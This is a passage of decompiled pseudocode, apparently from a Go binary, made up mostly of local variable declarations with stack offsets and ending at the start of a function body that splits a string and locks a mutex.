  char *v798; // [rsp+538h] [rbp-F68h]
  __int64 v799; // [rsp+540h] [rbp-F60h]
  __int64 v800; // [rsp+548h] [rbp-F58h]
  char *v801; // [rsp+550h] [rbp-F50h]
  unsigned __int64 v802; // [rsp+558h] [rbp-F48h]
  __int64 v803; // [rsp+560h] [rbp-F40h]
  __int64 v804; // [rsp+568h] [rbp-F38h]
  char *v805; // [rsp+570h] [rbp-F30h]
  __int64 v806; // [rsp+578h] [rbp-F28h]
  __int64 v807; // [rsp+580h] [rbp-F20h]
  __int64 v808; // [rsp+588h] [rbp-F18h]
  __int64 v809; // [rsp+590h] [rbp-F10h]
  char *v810; // [rsp+598h] [rbp-F08h]
  __int64 v811; // [rsp+5A0h] [rbp-F00h]
  __int64 v812; // [rsp+5A8h] [rbp-EF8h]
  char *v813; // [rsp+5B0h] [rbp-EF0h]
  __int64 v814; // [rsp+5B8h] [rbp-EE8h]
  __int64 v815; // [rsp+5C0h] [rbp-EE0h]
  __int64 v816; // [rsp+5C8h] [rbp-ED8h]
  __int64 v817; // [rsp+5D0h] [rbp-ED0h]
  __int64 v818; // [rsp+5D8h] [rbp-EC8h]
  __int64 v819; // [rsp+5E0h] [rbp-EC0h]
  _QWORD_x2 v820; // [rsp+5E8h] [rbp-EB8h] BYREF
  _QWORD_x2 v821; // [rsp+5F8h] [rbp-EA8h] BYREF
  char v822[32]; // [rsp+608h] [rbp-E98h] BYREF
  char v823[32]; // [rsp+628h] [rbp-E78h] BYREF
  char v824[32]; // [rsp+648h] [rbp-E58h] BYREF
  char v825[32]; // [rsp+668h] [rbp-E38h] BYREF
  char v826[32]; // [rsp+688h] [rbp-E18h] BYREF
  char v827[32]; // [rsp+6A8h] [rbp-DF8h] BYREF
  char v828[32]; // [rsp+6C8h] [rbp-DD8h] BYREF
  char v829[32]; // [rsp+6E8h] [rbp-DB8h] BYREF
  char v830[32]; // [rsp+708h] [rbp-D98h] BYREF
  char v831[32]; // [rsp+728h] [rbp-D78h] BYREF
  char v832[32]; // [rsp+748h] [rbp-D58h] BYREF
  char v833[32]; // [rsp+768h] [rbp-D38h] BYREF
  char v834[32]; // [rsp+788h] [rbp-D18h] BYREF
  char v835[32]; // [rsp+7A8h] [rbp-CF8h] BYREF
  char v836; // [rsp+7C8h] [rbp-CD8h] BYREF
  char v837; // [rsp+7E8h] [rbp-CB8h] BYREF
  _QWORD *v838; // [rsp+800h] [rbp-CA0h]
  char v839; // [rsp+830h] [rbp-C70h] BYREF
  _QWORD *v840; // [rsp+848h] [rbp-C58h]
  void **v841; // [rsp+878h] [rbp-C28h]
  _QWORD *v842; // [rsp+880h] [rbp-C20h]
  __int64 v843; // [rsp+888h] [rbp-C18h]
  __int64 v844; // [rsp+890h] [rbp-C10h]
  __int64 v845; // [rsp+898h] [rbp-C08h]
  __int64 v846; // [rsp+8A0h] [rbp-C00h]
  __int64 v847; // [rsp+8A8h] [rbp-BF8h]
  __int64 v848; // [rsp+8B0h] [rbp-BF0h]
  __int64 v849; // [rsp+8B8h] [rbp-BE8h]
  void *v850; // [rsp+8C0h] [rbp-BE0h]
  __int64 v851; // [rsp+8C8h] [rbp-BD8h]
  `*os.File` v852; // [rsp+8D0h] [rbp-BD0h]
  uint8 *v853; // [rsp+8D8h] [rbp-BC8h]
  uint8 *v854; // [rsp+8E0h] [rbp-BC0h]
  __int64 v855; // [rsp+8E8h] [rbp-BB8h]
  __int64 v856; // [rsp+8F0h] [rbp-BB0h]
  uint8 *v857; // [rsp+8F8h] [rbp-BA8h]
  __int64 v858; // [rsp+900h] [rbp-BA0h]
  __int64 v859; // [rsp+908h] [rbp-B98h]
  __int64 v860; // [rsp+910h] [rbp-B90h]
  __int64 v861; // [rsp+918h] [rbp-B88h]
  __int64 v862; // [rsp+920h] [rbp-B80h]
  __int64 v863; // [rsp+928h] [rbp-B78h]
  __int64 v864; // [rsp+930h] [rbp-B70h]
  _QWORD *v865; // [rsp+938h] [rbp-B68h]
  `*os.File` v866; // [rsp+940h] [rbp-B60h]
  __int64 v867; // [rsp+948h] [rbp-B58h]
  `[]uint8` v868; // [rsp+950h] [rbp-B50h]
  __int64 v869; // [rsp+968h] [rbp-B38h]
  uint8 *v870; // [rsp+970h] [rbp-B30h]
  uint8 *v871; // [rsp+978h] [rbp-B28h]
  uint8 *v872; // [rsp+980h] [rbp-B20h]
  uint8 *v873; // [rsp+988h] [rbp-B18h]
  const char *v874; // [rsp+990h] [rbp-B10h]
  const char *v875; // [rsp+998h] [rbp-B08h]
  const char *v876; // [rsp+9A0h] [rbp-B00h]
  const char *v877; // [rsp+9A8h] [rbp-AF8h]
  const char *v878; // [rsp+9B0h] [rbp-AF0h]
  const char *v879; // [rsp+9B8h] [rbp-AE8h]
  __int64 v880; // [rsp+9C0h] [rbp-AE0h]
  const char *v881; // [rsp+9C8h] [rbp-AD8h]
  const char *v882; // [rsp+9D0h] [rbp-AD0h]
  const char *v883; // [rsp+9D8h] [rbp-AC8h]
  __int64 v884; // [rsp+9E0h] [rbp-AC0h]
  const char *v885; // [rsp+9E8h] [rbp-AB8h]
  const char *v886; // [rsp+9F0h] [rbp-AB0h]
  const char *v887; // [rsp+9F8h] [rbp-AA8h]
  const char *v888; // [rsp+A00h] [rbp-AA0h]
  const char *v889; // [rsp+A08h] [rbp-A98h]
  const char *v890; // [rsp+A10h] [rbp-A90h]
  const char *v891; // [rsp+A18h] [rbp-A88h]
  const char *v892; // [rsp+A20h] [rbp-A80h]
  const char *v893; // [rsp+A28h] [rbp-A78h]
  uint8 *v894; // [rsp+A30h] [rbp-A70h]
  uint8 *array; // [rsp+A38h] [rbp-A68h]
  uint8 *v896; // [rsp+A40h] [rbp-A60h]
  __int64 v897; // [rsp+A48h] [rbp-A58h]
  __int64 v898; // [rsp+A50h] [rbp-A50h]
  __int64 v899; // [rsp+A58h] [rbp-A48h]
  __int64 v900; // [rsp+A60h] [rbp-A40h]
  __int64 v901; // [rsp+A68h] [rbp-A38h]
  __int64 v902; // [rsp+A70h] [rbp-A30h]
  __int64 v903; // [rsp+A78h] [rbp-A28h]
  __int64 v904; // [rsp+A80h] [rbp-A20h]
  __int64 v905; // [rsp+A88h] [rbp-A18h]
  __int64 v906; // [rsp+A90h] [rbp-A10h]
  __int64 v907; // [rsp+A98h] [rbp-A08h]
  __int64 v908; // [rsp+AA0h] [rbp-A00h]
  __int64 v909; // [rsp+AA8h] [rbp-9F8h]
  __int64 v910; // [rsp+AB0h] [rbp-9F0h]
  __int64 v911; // [rsp+AB8h] [rbp-9E8h]
  __int64 v912; // [rsp+AC0h] [rbp-9E0h]
  __int64 v913; // [rsp+AC8h] [rbp-9D8h]
  __int64 v914; // [rsp+AD0h] [rbp-9D0h]
  __int64 v915; // [rsp+AD8h] [rbp-9C8h]
  `[]uint8` v916; // [rsp+AE0h] [rbp-9C0h]
  __int64 v917; // [rsp+AF8h] [rbp-9A8h]
  __int64 v918; // [rsp+B00h] [rbp-9A0h]
  __int64 v919; // [rsp+B08h] [rbp-998h]
  __int64 v920; // [rsp+B10h] [rbp-990h]
  __int64 v921; // [rsp+B18h] [rbp-988h]
  __int64 v922; // [rsp+B20h] [rbp-980h]
  __int64 v923; // [rsp+B28h] [rbp-978h]
  __int64 v924; // [rsp+B30h] [rbp-970h]
  __int64 v925; // [rsp+B38h] [rbp-968h]
  char *v926; // [rsp+B40h] [rbp-960h]
  void **v927; // [rsp+B48h] [rbp-958h]
  _QWORD *v928; // [rsp+B50h] [rbp-950h]
  __int64 *v929; // [rsp+B58h] [rbp-948h]
  __int64 v930; // [rsp+B60h] [rbp-940h]
  __int64 v931; // [rsp+B68h] [rbp-938h]
  __int64 v932; // [rsp+B70h] [rbp-930h]
  __int64 v933; // [rsp+B78h] [rbp-928h]
  __int64 v934; // [rsp+B80h] [rbp-920h]
  char *v935; // [rsp+B88h] [rbp-918h]
  const char *v936; // [rsp+B90h] [rbp-910h]
  _QWORD *v937; // [rsp+B98h] [rbp-908h]
  _QWORD *v938; // [rsp+BA0h] [rbp-900h]
  const char *v939; // [rsp+BA8h] [rbp-8F8h]
  _QWORD *v940; // [rsp+BB0h] [rbp-8F0h]
  char *v941; // [rsp+BB8h] [rbp-8E8h]
  _QWORD *v942; // [rsp+BC0h] [rbp-8E0h]
  uint8 *v943; // [rsp+BC8h] [rbp-8D8h]
  _QWORD *v944; // [rsp+BD0h] [rbp-8D0h]
  uint8 *v945; // [rsp+BD8h] [rbp-8C8h]
  _QWORD *v946; // [rsp+BE0h] [rbp-8C0h]
  _QWORD *v947; // [rsp+BE8h] [rbp-8B8h]
  uint8 *v948; // [rsp+BF0h] [rbp-8B0h]
  _QWORD *v949; // [rsp+BF8h] [rbp-8A8h]
  _QWORD *v950; // [rsp+C00h] [rbp-8A0h]
  char *v951; // [rsp+C08h] [rbp-898h]
  uint8 *v952; // [rsp+C10h] [rbp-890h]
  _2__QWORDs v953; // [rsp+C18h] [rbp-888h]
  _QWORD v954[2]; // [rsp+C28h] [rbp-878h] BYREF
  _QWORD v955[2]; // [rsp+C38h] [rbp-868h] BYREF
  __int128 v956; // [rsp+C48h] [rbp-858h] BYREF
  __int64 v957; // [rsp+C58h] [rbp-848h]
  __int64 v958; // [rsp+C60h] [rbp-840h]
  __int64 v959; // [rsp+C68h] [rbp-838h]
  __int128 v960; // [rsp+C70h] [rbp-830h] BYREF
  __int128 v961; // [rsp+C80h] [rbp-820h]
  __int128 v962; // [rsp+C90h] [rbp-810h] BYREF
  __int128 v963; // [rsp+CA0h] [rbp-800h]
  __int128 v964; // [rsp+CB0h] [rbp-7F0h]
  _QWORD v965[12]; // [rsp+CC0h] [rbp-7E0h] BYREF
  _QWORD v966[8]; // [rsp+D20h] [rbp-780h] BYREF
  _2__QWORDs v967; // [rsp+D60h] [rbp-740h]
  void *v968; // [rsp+D70h] [rbp-730h]
  __int64 v969; // [rsp+D78h] [rbp-728h]
  _QWORD v970[12]; // [rsp+D80h] [rbp-720h] BYREF
  _QWORD v971[12]; // [rsp+DE0h] [rbp-6C0h] BYREF
  _QWORD v972[12]; // [rsp+E40h] [rbp-660h] BYREF
  _QWORD v973[15]; // [rsp+EA0h] [rbp-600h]
  _QWORD v974[15]; // [rsp+F18h] [rbp-588h]
  _QWORD v975[15]; // [rsp+F90h] [rbp-510h] BYREF
  _QWORD v976[16]; // [rsp+1008h] [rbp-498h] BYREF
  _QWORD v977[18]; // [rsp+1088h] [rbp-418h] BYREF
  _QWORD v978[20]; // [rsp+1118h] [rbp-388h] BYREF
  _QWORD v979[22]; // [rsp+11B8h] [rbp-2E8h] BYREF
  _QWORD v980[34]; // [rsp+1268h] [rbp-238h] BYREF
  _QWORD v981[37]; // [rsp+1378h] [rbp-128h] BYREF
  _UNKNOWN *retaddr; // [rsp+14A0h] [rbp+0h] BYREF
  __int64 v983; // [rsp+14A8h] [rbp+8h]
  __int64 v984; // [rsp+14A8h] [rbp+8h]
  __int64 v985; // [rsp+14B0h] [rbp+10h]
  __int64 v986; // [rsp+14B0h] [rbp+10h]
  void *v987; // [rsp+14B8h] [rbp+18h]
  void *v988; // [rsp+14B8h] [rbp+18h]
  __int64 v989; // [rsp+14C0h] [rbp+20h]
  __int64 v990; // [rsp+14C0h] [rbp+20h]
  const char *v991; // [rsp+14C8h] [rbp+28h]
  const char *v992; // [rsp+14C8h] [rbp+28h]
  __int64 v993; // [rsp+14D0h] [rbp+30h]
  __int64 v994; // [rsp+14D0h] [rbp+30h]
  __int64 v995; // [rsp+14D8h] [rbp+38h]
  __int64 v996; // [rsp+14D8h] [rbp+38h]
  __int64 v997; // [rsp+14E0h] [rbp+40h]
  __int64 v998; // [rsp+14E0h] [rbp+40h]
  char v999; // [rsp+14E8h] [rbp+48h]
  char v1000; // [rsp+14E8h] [rbp+48h]
  $BFC17A1410E9F94326BAB5EDAB1A2D7C *v1001; // 0:rax.8
  $FAF8C44C7A05EE7126AC0D3975D1711A *v1002; // 0:rax.8
  `struct { F uintptr; .autotmp_506 string }` *v1003; // 0:rax.8
  `struct { F uintptr; .autotmp_507 string }` *v1004; // 0:rax.8
  _2__DWORDs v1005; // 0:kr18_8.8
  _QWORD_x2 v1006; // 0:^10.16
  __QWORD__BYTE v1007; // 0:kr20_16.16
  __QWORD__BYTE v1008; // 0:kr30_16.16
  __QWORD__BYTE v1009; // 0:kr40_16.16
  _2__QWORDs v1010; // 0:kr50_16.16
  _2__QWORDs v1011; // 0:kr80_16.16
  _2__QWORDs v1012; // 0:kr90_16.16
  _2__QWORDs v1013; // 0:krA0_16.16
  _2__QWORDs v1014; // 0:krB0_16.16
  _2__QWORDs v1015; // 0:krE0_16.16
  _2__QWORDs v1016; // 0:krF0_16.16
  _2__QWORDs v1017; // 0:kr100_16.16
  _2__QWORDs v1018; // 0:kr110_16.16
  _2__QWORDs v1019; // 0:kr120_16.16
  _2__QWORDs v1020; // 0:kr130_16.16
  _2__QWORDs v1021; // 0:kr140_16.16
  _2__QWORDs v1022; // 0:kr150_16.16
  _2__QWORDs v1023; // 0:kr160_16.16
  _2__QWORDs v1024; // 0:kr170_16.16
  _2__QWORDs v1025; // 0:kr180_16.16
  _2__QWORDs v1026; // 0:kr190_16.16
  _2__QWORDs v1027; // 0:kr1A0_16.16
  _2__QWORDs v1028; // 0:kr1B0_16.16
  _2__QWORDs v1029; // 0:kr1C0_16.16
  _2__QWORDs v1030; // 0:kr1D0_16.16
  _2__QWORDs v1031; // 0:kr1E0_16.16
  _2__QWORDs v1032; // 0:kr1F0_16.16
  _2__QWORDs v1033; // 0:kr220_16.16
  _2__QWORDs v1034; // 0:kr230_16.16
  _2__QWORDs v1035; // 0:kr240_16.16
  _2__QWORDs v1036; // 0:kr250_16.16
  _2__QWORDs v1037; // 0:kr260_16.16
  _2__QWORDs v1038; // 0:kr270_16.16
  _2__QWORDs v1039; // 0:kr280_16.16
  _2__QWORDs v1040; // 0:kr290_16.16
  _2__QWORDs v1041; // 0:kr2A0_16.16
  _2__QWORDs v1042; // 0:kr2B0_16.16
  _2__QWORDs v1043; // 0:kr2C0_16.16
  _2__QWORDs v1044; // 0:kr2D0_16.16
  _2__QWORDs v1045; // 0:kr300_16.16
  _2__QWORDs v1046; // 0:kr310_16.16
  _2__QWORDs v1047; // 0:kr320_16.16
  _2__QWORDs v1048; // 0:kr330_16.16
  _2__QWORDs v1049; // 0:kr340_16.16
  _2__QWORDs v1050; // 0:kr350_16.16
  _2__QWORDs v1051; // 0:kr360_16.16
  _2__QWORDs v1052; // 0:kr370_16.16
  _2__QWORDs v1053; // 0:kr380_16.16
  _2__QWORDs v1054; // 0:kr390_16.16
  _2__QWORDs v1055; // 0:kr3A0_16.16
  _2__QWORDs v1056; // 0:kr3B0_16.16
  _2__QWORDs v1057; // 0:kr3C0_16.16
  _2__QWORDs v1058; // 0:kr3D0_16.16
  _2__QWORDs v1059; // 0:kr3E0_16.16
  _2__QWORDs v1060; // 0:kr3F0_16.16
  _2__QWORDs v1061; // 0:kr400_16.16
  _2__QWORDs v1062; // 0:kr410_16.16
  _2__QWORDs v1063; // 0:kr420_16.16
  _2__QWORDs v1064; // 0:kr430_16.16
  _2__QWORDs v1065; // 0:kr460_16.16
  _2__QWORDs v1066; // 0:kr470_16.16
  _2__QWORDs v1067; // 0:kr480_16.16
  _2__QWORDs v1068; // 0:kr490_16.16
  _2__QWORDs v1069; // 0:kr4A0_16.16
  _2__QWORDs v1070; // 0:kr4B0_16.16
  _2__QWORDs v1071; // 0:kr4C0_16.16
  _2__QWORDs v1072; // 0:kr4D0_16.16
  _2__QWORDs v1073; // 0:kr4E0_16.16
  _2__QWORDs v1074; // 0:kr4F0_16.16
  _2__QWORDs v1075; // 0:kr500_16.16
  _2__QWORDs v1076; // 0:kr510_16.16
  _2__QWORDs v1077; // 0:kr520_16.16
  _2__QWORDs v1078; // 0:kr530_16.16
  _2__QWORDs v1079; // 0:kr540_16.16
  _2__QWORDs v1080; // 0:kr550_16.16
  _2__QWORDs v1081; // 0:kr560_16.16
  _2__QWORDs v1082; // 0:kr570_16.16
  _2__QWORDs v1083; // 0:kr580_16.16
  _2__QWORDs v1084; // 0:kr590_16.16
  _2__QWORDs v1085; // 0:kr5C0_16.16
  _2__QWORDs v1086; // 0:kr5D0_16.16
  _2__QWORDs v1087; // 0:kr5E0_16.16
  _2__QWORDs v1088; // 0:kr5F0_16.16
  _2__QWORDs v1089; // 0:kr600_16.16
  _2__QWORDs v1090; // 0:kr610_16.16
  _2__QWORDs v1091; // 0:kr720_16.16
  _2__QWORDs v1092; // 0:kr730_16.16
  _2__QWORDs v1093; // 0:kr750_16.16
  _2__QWORDs v1094; // 0:kr780_16.16
  _2__QWORDs v1095; // 0:kr790_16.16
  _2__QWORDs v1096; // 0:kr7A0_16.16
  _2__QWORDs v1097; // 0:kr7B0_16.16
  _2__QWORDs v1098; // 0:kr7C0_16.16
  _2__QWORDs v1099; // 0:kr820_16.16
  _2__QWORDs v1100; // 0:kr880_16.16
  _2__QWORDs v1101; // 0:kr890_16.16
  _2__QWORDs v1102; // 0:kr8A0_16.16
  _2__QWORDs v1103; // 0:kr8B0_16.16
  _2__QWORDs v1104; // 0:kr8C0_16.16
  _2__QWORDs v1105; // 0:kr8D0_16.16
  _2__QWORDs v1106; // 0:kr920_16.16
  _2__QWORDs v1107; // 0:kr930_16.16
  _2__QWORDs v1108; // 0:kr940_16.16
  _2__QWORDs v1109; // 0:kr950_16.16
  _2__QWORDs v1110; // 0:kr960_16.16
  _2__QWORDs v1111; // 0:kr970_16.16
  _2__QWORDs v1112; // 0:kr9A0_16.16
  _2__QWORDs v1113; // 0:kr9B0_16.16
  _2__QWORDs v1114; // 0:krA40_16.16
  _2__QWORDs v1115; // 0:krA50_16.16
  _2__QWORDs v1116; // 0:krA60_16.16
  _2__QWORDs v1117; // 0:krA70_16.16
  _2__QWORDs v1118; // 0:krAA0_16.16
  _2__QWORDs v1119; // 0:krAB0_16.16
  _2__QWORDs v1120; // 0:krB40_16.16
  _2__QWORDs v1121; // 0:krB50_16.16
  _2__QWORDs v1122; // 0:krB60_16.16
  _2__QWORDs v1123; // 0:krB70_16.16
  _2__QWORDs v1124; // 0:krB80_16.16
  __QWORD__BYTE v1125; // 0:krBD0_16.16
  _2__QWORDs v1126; // 0:krBE0_16.16
  _2__QWORDs v1127; // 0:krBF0_16.16
  _2__QWORDs v1128; // 0:krC00_16.16
  _2__QWORDs v1129; // 0:krC10_16.16
  _2__QWORDs v1130; // 0:krC20_16.16
  _2__QWORDs v1131; // 0:krC30_16.16
  _2__QWORDs v1132; // 0:krC70_16.16
  _2__QWORDs v1133; // 0:krCD0_16.16
  _2__QWORDs v1134; // 0:krD10_16.16
  _2__QWORDs v1135; // 0:krD90_16.16
  _2__QWORDs v1136; // 0:krDA0_16.16
  _2__QWORDs v1137; // 0:krE90_16.16
  _2__QWORDs v1138; // 0:krEA0_16.16
  _2__QWORDs v1139; // 0:krEB0_16.16
  _2__QWORDs v1140; // 0:krEE0_16.16
  _2__QWORDs v1141; // 0:krF80_16.16
  _2__QWORDs v1142; // 0:krF90_16.16
  _2__QWORDs v1143; // 0:krFA0_16.16
  _2__QWORDs v1144; // 0:krFB0_16.16
  _2__QWORDs v1145; // 0:kr1000_16.16
  _2__QWORDs v1146; // 0:kr1010_16.16
  _2__QWORDs v1147; // 0:kr1050_16.16
  _2__QWORDs v1148; // 0:kr10D0_16.16
  _2__QWORDs v1149; // 0:kr1120_16.16
  _2__QWORDs v1150; // 0:kr1130_16.16
  _2__QWORDs v1151; // 0:kr1160_16.16
  _2__QWORDs v1152; // 0:kr1170_16.16
  _2__QWORDs v1153; // 0:kr1190_16.16
  _2__QWORDs v1154; // 0:kr1210_16.16
  _2__QWORDs v1155; // 0:kr1230_16.16
  _2__QWORDs v1156; // 0:kr1240_16.16
  _2__QWORDs v1157; // 0:kr1250_16.16
  _2__QWORDs v1158; // 0:kr1260_16.16
  _2__QWORDs v1159; // 0:kr1270_16.16
  _2__QWORDs v1160; // 0:kr12B0_16.16
  _2__QWORDs v1161; // 0:kr12C0_16.16
  _2__QWORDs v1162; // 0:kr12D0_16.16
  _2__QWORDs v1163; // 0:kr12E0_16.16
  _2__QWORDs v1164; // 0:kr1320_16.16
  _2__QWORDs v1165; // 0:kr1330_16.16
  _2__QWORDs v1166; // 0:kr1340_16.16
  _2__QWORDs v1167; // 0:kr1350_16.16
  _2__QWORDs v1168; // 0:kr1420_16.16
  _2__QWORDs jmp_opcode; // 0:kr1430_16.16
  _2__QWORDs v1170; // 0:kr14C0_16.16
  _2__QWORDs v1171; // 0:kr14D0_16.16
  _2__QWORDs v1172; // 0:kr1500_16.16
  _2__QWORDs v1173; // 0:kr1510_16.16
  _2__QWORDs v1174; // 0:kr1580_16.16
  _2__QWORDs v1175; // 0:kr1590_16.16
  _2__QWORDs v1176; // 0:kr15B0_16.16
  _2__QWORDs v1177; // 0:kr15D0_16.16
  _2__QWORDs v1178; // 0:kr1600_16.16
  _2__QWORDs v1179; // 0:kr1620_16.16
  _2__QWORDs v1180; // 0:kr1630_16.16
  _2__QWORDs v1181; // 0:kr1640_16.16
  _2__QWORDs v1182; // 0:kr1650_16.16
  _2__QWORDs v1183; // 0:kr1660_16.16
  _2__QWORDs v1184; // 0:kr1670_16.16
  _2__QWORDs v1185; // 0:kr1690_16.16
  _2__QWORDs v1186; // 0:kr16A0_16.16
  _2__QWORDs v1187; // 0:kr16B0_16.16
  _2__QWORDs v1188; // 0:kr16C0_16.16
  __QWORD__BYTE v1189; // 0:kr16D0_16.16
  _2__QWORDs v1190; // 0:kr1720_16.16
  _2__QWORDs v1191; // 0:kr1730_16.16
  _2__QWORDs v1192; // 0:kr1740_16.16
  __QWORD__BYTE v1193; // 0:kr1750_16.16
  _2__QWORDs v1194; // 0:kr1780_16.16
  _2__QWORDs v1195; // 0:kr1790_16.16
  _2__QWORDs v1196; // 0:kr17A0_16.16
  _2__QWORDs v1197; // 0:kr17C0_16.16
  __QWORD__BYTE v1198; // 0:kr17D0_16.16
  __QWORD__BYTE v1199; // 0:kr17E0_16.16
  _2__QWORDs v1200; // 0:kr17F0_16.16
  _2__QWORDs v1201; // 0:kr1800_16.16
  _2__QWORDs v1202; // 0:kr1810_16.16
  _2__QWORDs v1203; // 0:kr1820_16.16
  _2__QWORDs v1204; // 0:kr1830_16.16
  _2__QWORDs v1205; // 0:kr1840_16.16
  _2__QWORDs v1206; // 0:kr1850_16.16
  _2__QWORDs v1207; // 0:kr18C0_16.16
  _2__QWORDs v1208; // 0:kr18D0_16.16
  _2__QWORDs v1209; // 0:kr18E0_16.16
  _2__QWORDs v1210; // 0:kr18F0_16.16
  _2__QWORDs v1211; // 0:kr1900_16.16
  _2__QWORDs v1212; // 0:kr1940_16.16
  _2__QWORDs v1213; // 0:kr1950_16.16
  _2__QWORDs v1214; // 0:kr19D0_16.16
  _2__QWORDs v1215; // 0:kr1A10_16.16
  _2__QWORDs v1216; // 0:kr1A50_16.16
  _2__QWORDs v1217; // 0:kr1A90_16.16
  _2__QWORDs v1218; // 0:kr1B10_16.16
  _2__QWORDs v1219; // 0:kr1B20_16.16
  _2__QWORDs v1220; // 0:kr1B90_16.16
  _2__QWORDs v1221; // 0:kr1C10_16.16
  _2__QWORDs v1222; // 0:kr1C20_16.16
  _2__QWORDs v1223; // 0:kr1CA0_16.16
  _2__QWORDs v1224; // 0:kr1CC0_16.16
  _2__QWORDs v1225; // 0:kr1CD0_16.16
  _2__QWORDs v1226; // 0:kr1CE0_16.16
  _2__QWORDs v1227; // 0:kr1CF0_16.16
  _2__QWORDs v1228; // 0:kr1D00_16.16
  _2__QWORDs v1229; // 0:kr1D10_16.16
  _2__QWORDs v1230; // 0:kr1D20_16.16
  _3__QWORDs v1231; // 0:kr00_24.24
  _3__QWORDs v1232; // 0:kr60_24.24
  _3__QWORDs v1233; // 0:krC0_24.24
  _3__QWORDs v1234; // 0:kr200_24.24
  _3__QWORDs v1235; // 0:kr2E0_24.24
  _3__QWORDs v1236; // 0:kr5A0_24.24
  _3__QWORDs v1237; // 0:kr620_24.24
  _3__QWORDs v1238; // 0:kr760_24.24
  _3__QWORDs v1239; // 0:kr7E0_24.24
  _3__QWORDs v1240; // 0:kr8E0_24.24
  _3__QWORDs v1241; // 0:kr908_24.24
  _3__QWORDs v1242; // 0:kr980_24.24
  _3__QWORDs v1243; // 0:kr9C0_24.24
  _3__QWORDs v1244; // 0:kr9E8_24.24
  _3__QWORDs v1245; // 0:krA00_24.24
  _3__QWORDs v1246; // 0:krA28_24.24
  _3__QWORDs v1247; // 0:krA80_24.24
  _3__QWORDs v1248; // 0:krB20_24.24
  _3__QWORDs v1249; // 0:krBA0_24.24
  _3__QWORDs v1250; // 0:krC40_24.24
  _3__QWORDs v1251; // 0:krC80_24.24
  _3__QWORDs v1252; // 0:krCE0_24.24
  _3__QWORDs v1253; // 0:krD20_24.24
  _3__QWORDs v1254; // 0:krD48_24.24
  _3__QWORDs v1255; // 0:krE28_24.24
  _3__QWORDs v1256; // 0:krE40_24.24
  _3__QWORDs v1257; // 0:krEC0_24.24
  _3__QWORDs v1258; // 0:krF68_24.24
  _3__QWORDs v1259; // 0:krFC0_24.24
  _3__QWORDs v1260; // 0:krFE8_24.24
  _3__QWORDs v1261; // 0:kr1060_24.24
  _3__QWORDs v1262; // 0:kr1088_24.24
  _3__QWORDs v1263; // 0:kr1140_24.24
  _3__QWORDs v1264; // 0:kr11A0_24.24
  _3__QWORDs v1265; // 0:kr11C8_24.24
  _3__QWORDs v1266; // 0:kr1280_24.24
  _3__QWORDs v1267; // 0:kr1300_24.24
  _3__QWORDs v1268; // 0:kr1360_24.24
  _3__QWORDs v1269; // 0:kr13A0_24.24
  _3__QWORDs v1270; // 0:kr13E0_24.24
  _3__QWORDs v1271; // 0:kr1408_24.24
  _3__QWORDs v1272; // 0:kr1440_24.24
  _3__QWORDs v1273; // 0:kr14A0_24.24
  _3__QWORDs v1274; // 0:kr14E0_24.24
  _3__QWORDs v1275; // 0:kr15E0_24.24
  _3__QWORDs v1276; // 0:kr16E0_24.24
  _3__QWORDs v1277; // 0:kr1708_24.24
  _3__QWORDs v1278; // 0:kr1760_24.24
  _3__QWORDs v1279; // 0:kr1880_24.24
  _3__QWORDs v1280; // 0:kr18A8_24.24
  _3__QWORDs v1281; // 0:kr1920_24.24
  _signed___int64_error v1282; // 0:kr1960_24.24
  _signed___int64_error v1283; // 0:kr1988_24.24
  _3__QWORDs v1284; // 0:kr1AC8_24.24
  _3__QWORDs v1285; // 0:kr1BC8_24.24
  _4__QWORDs v1286; // 0:kr440_32.32
  _4__QWORDs v1287; // 0:kr640_32.32
  _4__QWORDs v1288; // 0:kr800_32.32
  _4__QWORDs v1289; // 0:krAC0_32.32
  _4__QWORDs v1290; // 0:kr1B60_32.32
  `_[]uint8_error` v1291; // 0:kr19A0_40.40
  _5__QWORDs File; // 0:kr19E0_40.40
  `_[]uint8_error` v1293; // 0:kr1A20_40.40
  _5__QWORDs v1294; // 0:kr1A60_40.40
  _2__DWORDs__QWORD_6__DWORDs v1295; // 0:kr1BE8_40.40
  _2__DWORDs__QWORD_6__DWORDs v1296; // 0:kr1C30_40.40
  _2__DWORDs__QWORD_6__DWORDs v1297; // 0:kr1C78_40.40
  _3__QWORDs_6__DWORDs v1298; // 0:krCA0_48.48
  _3__QWORDs_6__DWORDs v1299; // 0:krD60_48.48
  _3__QWORDs_6__DWORDs v1300; // 0:krDB0_48.48
  _3__QWORDs_6__DWORDs v1301; // 0:krE60_48.48
  _3__QWORDs_6__DWORDs v1302; // 0:krEF0_48.48
  _3__QWORDs_6__DWORDs v1303; // 0:kr1020_48.48
  _3__QWORDs_6__DWORDs v1304; // 0:kr10A0_48.48
  _3__QWORDs_6__DWORDs v1305; // 0:kr10F0_48.48
  _3__QWORDs_6__DWORDs v1306; // 0:kr11E0_48.48
  _2__QWORDs__DWORD__QWORD_5__DWORDs v1307; // 0:krDE0_56.56
  _2__QWORDs__DWORD__QWORD_5__DWORDs v1308; // 0:krF20_56.56
  _2__QWORDs__DWORD_3__QWORDs_3__DWORDs v1309; // 0:krAE0_64.64
  __QWORD__DWORD_6__QWORDs__DWORD v1310; // 0:kr830_72.72
  _8__QWORDs__DWORD v1311; // 0:kr1458_72.72
  _8__QWORDs__DWORD v1312; // 0:kr1530_72.72
  _9__QWORDs__QWORD_x15 v1313; // 0:kr660_192.192
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v1315; // 0:rbx.8,8:rcx.8,16:rdi.8
  `[]uint8` v1316; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&retaddr < 0x1410 || (unsigned __int64)&v653[96] <= *(_QWORD *)(v9 + 16) )
  {
    v984 = a1;
    v986 = a2;
    v988 = a3;
    v990 = a4;
    v992 = a5;
    v994 = a6;
    v996 = a7;
    v998 = a8;
    v1000 = a9;
    runtime.morestack_noctxt();
    a1 = v984;
    a2 = v986;
    a3 = v988;
    a4 = v990;
    a5 = v992;
    a6 = v994;
    a7 = v996;
    a8 = v998;
    a9 = v1000;
  }
  v999 = a9;
  v997 = a8;
  v995 = a7;
  v983 = a1;
  v985 = a2;
  v989 = a4;
  v987 = a3;
  v993 = a6;
  v991 = a5;
  v654 = 0;
  v953 = 0;
  v1231 = strings.genSplit(a5, a6, &unk_910A68, 1, 0, -1);
  v842 = (_QWORD *)v1231._0;
  v666 = v1231._1;
  v668 = (char *)v1231._2;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
